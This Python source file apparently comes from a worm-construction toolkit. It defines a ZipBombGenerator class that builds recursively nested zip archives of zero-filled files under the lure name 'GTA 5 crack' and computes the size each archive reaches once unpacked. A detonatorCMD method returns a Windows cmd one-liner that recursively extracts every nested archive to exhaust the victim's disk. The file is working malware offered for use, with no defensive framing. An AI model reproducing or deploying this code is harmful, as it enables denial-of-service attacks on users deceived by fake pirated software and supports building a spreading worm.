from __future__ import annotations

import os
import shutil
import zipfile
from typing import TYPE_CHECKING

if TYPE_CHECKING:
    from ..worm_constructor_mods.master_raw import MasterRaw
    from .worm_tools import WormTools

class ZipBombGenerator:
    def __init__(self, worm_tool: WormTools,
            master_raw: MasterRaw,
            option: int = 1,
            depth: int = 1,
            dummy_size: int = 64,
            dummy_count: int = 1,
            zip_count: int = 8,
            dummy_name: str = "dummy",
            zip_name: str = "GTA 5 crack",
            part_name: str = "gta_5_part"):
        
        self.WT = worm_tool
        self.MASTER = master_raw
        self.DIR_OUTPUT = self.MASTER.dir_output
        self.msg = self.WT.msg
        self.name = self.WT.WC.name
        
        self.start_option = int(option)
        self.zip_depth = int(depth)
        self.dummy_size = int(dummy_size)
        self.dummy_count = int(dummy_count)
        self.file_count = int(zip_count)
        self.dummy_name = dummy_name
        self.zip_master_name = zip_name
        self.zip_part_name = part_name
        self.fpath_dummy = None
        self.fpath_master_zip = None
        self.fpath_part_zip = None
        self.work_dummy_file = []

        self.stat_zip_size = None
        self.stat_zip_after_size = None
        self.stat_zip_count = None

        self.setup()



    
    def setup(self, option: int = None, depth: int = None, dummy_size: int = None, dummy_count: int = None, zip_count: int = None, dummy_name: str = None, zip_name: str = None, part_name: str = None) -> None:
        if option:
            self.start_option = int(option)
        if depth:
            self.zip_depth = int(depth)
        if dummy_size:
            self.dummy_size = int(dummy_size)
        if dummy_count:
            self.dummy_count = int(dummy_count)
        if zip_count:
            self.file_count = int(zip_count)
        if dummy_name:
            self.dummy_name = dummy_name
        if zip_name:
            self.zip_master_name = zip_name
        if part_name:
            self.zip_part_name = part_name
        
        self.fpath_dummy = os.path.join(self.DIR_OUTPUT, self.dummy_name)
        self.fpath_master_zip = os.path.join(self.DIR_OUTPUT, self.zip_master_name)
        self.fpath_part_zip = os.path.join(self.DIR_OUTPUT, self.zip_part_name)
        self.work_dummy_file = []
        self.stat_zip_size = None
        self.stat_zip_after_size = None
        self.stat_zip_count = None
        
    @property
    def ZIP_BOMB(self) -> bytes:
        return self._load_zip_bomb()

    def startOption(self, option: int) -> None:
        match option:
            case 0:
                return
            case _:
                return
    
    def generate_dummy_file(self, fpath: str, size: int, count: int = None) -> None:
        if not count:
            count = self.dummy_count
        self.msg("msg", f"ZIP_BOMB: Generating {count} dummy file size: {size} MB ....", sender=self.name)
        with open(self.fpath_dummy, "w") as file:
            file.write((size * 1024 * 1024) * '0')
        self.work_dummy_file.append(self.fpath_dummy)
        if count > 1:
            for x in range(count - 1):
                fpath = f"{self.fpath_dummy}_{x}"
                shutil.copy(self.fpath_dummy, fpath)
                self.work_dummy_file.append(fpath)
        self.msg("msg", f"ZIP_BOMB: Dummy File Complete.", sender=self.name)
    
    def compress_single_file(self, in_file: str, out_file: str, arcname: str = None) -> None:
        self.msg("msg", f"ZIP_BOMB: compress file: {in_file} to {out_file}......", sender=self.name)
        if not arcname:
            arcname = os.path.basename(in_file)
        zf = zipfile.ZipFile(out_file, mode="w", allowZip64=True)
        zf.write(in_file, arcname=arcname, compress_type=zipfile.ZIP_DEFLATED)
        zf.close()
    
    def build_dummy_pack(self) -> str:
        self.msg("msg", f"ZIP_BOMB: Generating {self.dummy_count} dummy file size: {self.dummy_size} MB ....", sender=self.name)
        dname = os.path.dirname(self.fpath_dummy)
        with open(f"{self.fpath_dummy}_base", "w") as file:
            file.write((self.dummy_size * 1024 * 1024) * '0')
        dzip = zipfile.ZipFile(f"{self.fpath_dummy}.zip", mode="w", allowZip64=True)
        for x in range(self.dummy_count):
            dum_path = os.path.join(dname, f"{self.dummy_name}_{x}")
            shutil.copy(f"{self.fpath_dummy}_base", dum_path)
            dzip.write(dum_path, arcname=f"{self.dummy_name}_{x}", compress_type=zipfile.ZIP_DEFLATED)
            os.remove(dum_path)
        dzip.close()
        os.remove(f"{self.fpath_dummy}_base")
        self.msg("msg", f"ZIP_BOMB: Dummy pack complete.", sender=self.name)
        return f"{self.fpath_dummy}.zip"

    
    def build_zip_pack(self, src_zip: str, raw_out_name: str, count: int, no_zip_ext: bool = False) -> str:
        if no_zip_ext:
            zip_ext = ""
        else:
            zip_ext = ".zip"
        dname = os.path.dirname(src_zip)
        out_fpath = os.path.join(dname, raw_out_name)
        zf = zipfile.ZipFile(out_fpath, mode="w", allowZip64=True)
        for x in range(count):
            fpath = f"{out_fpath}-{x}"
            shutil.copy(src_zip, fpath)
            zf.write(fpath, arcname=f"{raw_out_name}-{x}{zip_ext}", compress_type=zipfile.ZIP_DEFLATED)
            os.remove(fpath)
        zf.close()
        return out_fpath
    
    def build_basic_bomb(self) -> str:
        self.msg("msg", f"ZIP_BOMB: Build ZIP BOMB. Dummy Size: {self.dummy_size} MB. Number of Zip Files: {self.file_count ** self.zip_depth} .......", sender=self.name)
        dummy_fpath = self.build_dummy_pack()
        shutil.copy(dummy_fpath, self.fpath_part_zip)
        os.remove(dummy_fpath)

        part_path = self.fpath_part_zip
        for x in range(self.zip_depth):
            part_name = os.path.basename(part_path)
            last_path = part_path
            part_path = self.build_zip_pack(part_path, f"{part_name}_{x}", self.file_count)
            os.remove(last_path)
        os.rename(part_path, self.fpath_master_zip)
        self.msg("msg", "ZIP_BOMB: Zip Bomb is ready.", sender=self.name)
        zb_size = os.path.getsize(self.fpath_master_zip) / 1024
        zb_size = f"{zb_size:.2f}"
        self.msg("msg", f"Zip Bomb single Dummy file size: {self.dummy_size} MB.", sender=self.name)
        self.msg("msg", f"Zip Bomb size: {zb_size} KB.", sender=self.name)
        zb_after = (self.dummy_count * (self.file_count ** self.zip_depth)) * (self.dummy_size * 1024 * 1024)
        zb_after = zb_after / (1024 * 1024 * 1024)
        zb_after = f"{zb_after:.2f}"
        self.msg("msg", f"Zip Bomb after detonate size: {zb_after} GB.", sender=self.name)
        self.stat_zip_count = self.file_count ** self.zip_depth
        self.stat_zip_size = zb_size
        self.stat_zip_after_size = zb_after
        return self.fpath_master_zip
        
    
    def _load_zip_bomb(self, fpath: str = None) -> bytes:
        if not fpath:
            fpath = self.fpath_master_zip
        try:
            with open(fpath, "rb") as file:
                data = file.read()
        except Exception as e:
            self.msg("error", f"[!!] ERROR Load ZipBomb code: {e} [!!]", sender=self.name)
            data = b""
        return data
    
    def detonatorCMD(self) -> str:
        fname, fext = os.path.splitext(self.zip_master_name)
        cmd = f'cmd /c mkdir {fname} 2>nul & tar -xf {self.zip_master_name} -C {fname} && for /r {fname} %i in (*.zip) do (mkdir \"%~dpni\" 2>nul & tar -xf \"%i\" -C \"%~dpni\" && del \"%i\")'
        
        return cmd

